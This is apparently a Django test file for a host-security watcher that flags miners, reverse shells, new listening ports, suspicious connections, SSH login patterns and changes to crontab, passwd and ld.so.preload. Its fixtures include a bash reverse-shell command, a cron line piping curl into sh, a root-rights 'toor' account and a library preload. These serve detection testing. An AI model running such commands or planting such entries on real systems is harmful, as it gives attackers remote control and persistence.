from types import SimpleNamespace
from unittest import mock

from django.test import TestCase, override_settings
from rest_framework.test import APIClient

from . import watch
from .models import SecurityAlert
from .test_security import HostFiles


def proc(pid, name, user='me', cmdline='', started=1000.0):
    return {'pid': pid, 'name': name, 'user': user, 'cpu': 0.0, 'kernel': False, 'cmdline': cmdline, 'started': started}


def port(n, address='0.0.0.0', pid=100, process='app', proto='tcp'):
    return {'port': n, 'address': address, 'proto': proto, 'pid': pid, 'process': process, 'cwd': '', 'cmdline': ''}


def titles():
    return [a.title for a in SecurityAlert.objects.filter(dismissed_at__isnull=True)]


class ProcessTests(TestCase):
    def setUp(self):
        for name, value in (('_exe', lambda pid: self.exes.get(pid, '')), ('_stdio_sockets', lambda pid: self.socks.get(pid, {}))):
            patch = mock.patch.object(watch, name, value)
            patch.start()
            self.addCleanup(patch.stop)
        self.exes, self.socks = {}, {}

    def test_miner_temp_memfd_and_masquerade_are_high(self):
        self.exes = {2: '/tmp/x/payload', 3: '/memfd: (deleted)', 4: '/usr/local/bin/kw'}
        watch.check_processes([proc(1, 'xmrig'), proc(2, 'payload'), proc(3, 'a'), proc(4, 'kw', cmdline='[kworker/0:1]')])
        severities = set(SecurityAlert.objects.values_list('severity', flat=True))
        self.assertEqual(severities, {'high'})
        self.assertEqual(SecurityAlert.objects.count(), 4)

    def test_appimage_mount_is_not_suspect(self):
        self.exes = {2: '/tmp/.mount_AppXyz/usr/bin/app'}
        watch.check_processes([proc(2, 'app')])
        self.assertEqual(titles(), [])

    def test_reverse_shell_command_line(self):
        watch.check_processes([proc(5, 'bash', cmdline='bash -c bash -i >& /dev/tcp/203.0.113.4/4444 0>&1')])
        self.assertIn('bash looks like a reverse shell', titles())

    def test_shell_wired_to_a_socket(self):
        self.socks = {6: {0: ('203.0.113.4', 9001)}}
        watch.check_processes([proc(6, 'sh'), proc(7, 'bash')])
        self.assertEqual(titles(), ['sh takes its input from 203.0.113.4:9001'])

    def test_same_process_is_one_alert_and_a_new_one_is_another(self):
        watch.check_processes([proc(1, 'xmrig')])
        watch.check_processes([proc(1, 'xmrig')])
        self.assertEqual(SecurityAlert.objects.count(), 1)
        watch.check_processes([proc(1, 'xmrig', started=2000.0)])
        self.assertEqual(SecurityAlert.objects.count(), 2)

    def test_ordinary_processes_are_quiet(self):
        self.exes = {1: '/usr/bin/python3', 2: '/usr/bin/bash'}
        watch.check_processes([proc(1, 'python3', cmdline='python3 manage.py serve'), proc(2, 'bash', cmdline='bash -i')])
        self.assertEqual(titles(), [])


class PortTests(TestCase):
    def setUp(self):
        patch = mock.patch.object(watch, '_exe', lambda pid: '')
        patch.start()
        self.addCleanup(patch.stop)

    def test_first_run_is_the_baseline(self):
        n, known = watch.check_ports([port(8000)], [], None)
        self.assertEqual((n, known), (0, ['8000/tcp:app']))

    def test_new_port_on_every_address_alerts_once(self):
        _, known = watch.check_ports([port(8000)], [], None)
        n, known = watch.check_ports([port(8000), port(6379, process='redis-server', pid=7)], [], known)
        self.assertEqual(n, 1)
        alert = SecurityAlert.objects.get()
        self.assertEqual((alert.severity, alert.title), ('high', 'redis-server opened :6379 to the network'))
        n, _ = watch.check_ports([port(6379, process='redis-server', pid=7)], [], known)
        self.assertEqual(n, 0)

    def test_local_only_port_is_quiet_but_a_listening_shell_is_not(self):
        n, _ = watch.check_ports([port(5173, address='127.0.0.1')], [], [])
        self.assertEqual(n, 0)
        n, _ = watch.check_ports([port(9001, address='127.0.0.1', process='nc', pid=9)], [], None)
        self.assertEqual(titles(), ['nc listens on :9001'])


class ConnectionTests(TestCase):
    def conn(self, rport, pid=10, ip='8.8.8.8'):
        return SimpleNamespace(status='ESTABLISHED', raddr=SimpleNamespace(ip=ip, port=rport), laddr=SimpleNamespace(port=50000), pid=pid)

    def test_backdoor_port_and_private_peers(self):
        conns = [self.conn(4444), self.conn(4444, pid=11, ip='192.168.1.5'), self.conn(443, pid=12)]
        with mock.patch.object(watch.psutil, 'net_connections', return_value=conns):
            watch.check_connections([proc(10, 'curl'), proc(11, 'x'), proc(12, 'firefox')])
        self.assertEqual(titles(), ['curl connects to 8.8.8.8:4444'])


class LoginTests(TestCase):
    def test_new_address_root_and_failures(self):
        lines = [
            'sshd[1]: Accepted publickey for me from 203.0.113.1 port 5000 ssh2',
            'sshd[1]: Accepted publickey for me from 203.0.113.1 port 5001 ssh2',
            'sshd[2]: Accepted password for root from 198.51.100.2 port 22 ssh2',
        ] + ['sshd[3]: Failed password for invalid user admin from 198.51.100.7 port 4 ssh2'] * 9
        n, known, fails = watch.check_logins(lines, [], {})
        self.assertEqual(n, 2)
        self.assertEqual(set(known), {'203.0.113.1', '198.51.100.2'})
        # The tenth failure crosses the line; more only add to the count.
        n, known, fails = watch.check_logins(['Invalid user x from 198.51.100.7 port 9'], known, fails)
        self.assertEqual(n, 1)
        watch.check_logins(['Invalid user y from 198.51.100.7 port 9'] * 5, known, fails)
        alert = SecurityAlert.objects.get(key__startswith='login:fail:')
        self.assertEqual(alert.count, 15)
        self.assertEqual(alert.title, '15 failed SSH logins from 198.51.100.7 today')

    def test_known_address_is_quiet(self):
        n, _, _ = watch.check_logins(['Accepted publickey for me from 203.0.113.1 port 1 ssh2'], ['203.0.113.1'], {})
        self.assertEqual(n, 0)


class FileTests(TestCase):
    def setUp(self):
        self.home = mock.patch.object(watch, '_host_home', lambda: __import__('pathlib').Path('/nonexistent'))
        self.home.start()
        self.addCleanup(self.home.stop)

    def test_new_cron_line_and_uid0_account(self):
        HostFiles(self, {'/etc/crontab': '0 * * * * root backup\n', '/etc/passwd': 'root:x:0:0::/root:/bin/sh\n'})
        n, known = watch.check_files(None)
        self.assertEqual(n, 0)
        HostFiles(self, {
            '/etc/crontab': '0 * * * * root backup\n* * * * * root curl -s http://x | sh\n',
            '/etc/passwd': 'root:x:0:0::/root:/bin/sh\ntoor:x:0:0::/root:/bin/sh\n',
        })
        n, _ = watch.check_files(known)
        self.assertEqual(n, 2)
        self.assertIn('/etc/crontab has new lines', titles())
        self.assertEqual(SecurityAlert.objects.get(kind='change', severity='high').title, 'toor is a new account with root’s rights')

    def test_preload_is_high_even_at_first_sight(self):
        HostFiles(self, {'/etc/ld.so.preload': '/usr/lib/libhide.so\n'})
        n, _ = watch.check_files(None)
        self.assertEqual(n, 1)


@override_settings(MARUMADO_TOKEN='test-token-that-is-long-enough')
class ApiTests(TestCase):
    def test_list_read_and_dismiss(self):
        watch.raise_alert('a', 'process', 'high', 'A', '')
        watch.raise_alert('b', 'port', 'low', 'B', '')
        client = APIClient()
        client.credentials(HTTP_AUTHORIZATION='Bearer test-token-that-is-long-enough')
        data = client.get('/api/security/alerts').json()
        self.assertEqual([a['read'] for a in data['alerts']], [False, False])
        first = data['alerts'][0]['id']
        client.post('/api/security/alerts', {'action': 'dismiss', 'ids': [first]}, format='json')
        data = client.post('/api/security/alerts', {'action': 'read'}, format='json').json()
        self.assertEqual(len(data['alerts']), 1)
        self.assertTrue(data['alerts'][0]['read'])
        self.assertEqual(client.post('/api/security/alerts', {'action': 'nope'}, format='json').status_code, 400)
